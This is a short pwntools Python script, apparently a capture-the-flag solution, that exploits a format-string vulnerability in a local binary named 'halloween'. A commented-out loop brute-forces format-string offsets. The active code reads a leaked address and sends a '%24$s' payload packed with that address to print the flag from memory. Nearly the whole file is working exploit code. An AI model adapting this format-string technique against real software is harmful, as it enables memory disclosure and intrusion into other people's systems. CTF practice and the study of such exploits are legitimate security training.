from pwn import *


# outputs = []
# for i in range(40):
# 	p = process("./binaries/halloween")

# 	p.recv(4096)
# 	# p.recvuntil(b'@')
# 	flag_addr = int(p.recvuntil(b' ', drop=True), 16)
# 	payload = b'.' * (0x100 - 0x80) + f'%{i}$pAAAABBBB'.encode() + p64(flag_addr)
# 	p.sendline(payload);
# 	outputs.append(f'{i}: '.encode() + p.recv(4096))
# 	p.close()

# for o in outputs:
# 	print(o)
# # p.interactive()

p = process("./binaries/halloween")

p.recvuntil(b'@')
flag_addr = int(p.recvuntil(b' ', drop=True), 16)
print(hex(flag_addr))
p.recv(4096)
payload = b'.' * (0x100 - 0x80) + f'%24$s...AAAABBBB'.encode() + p64(flag_addr)
p.sendline(payload)
print(hex(flag_addr))
p.interactive()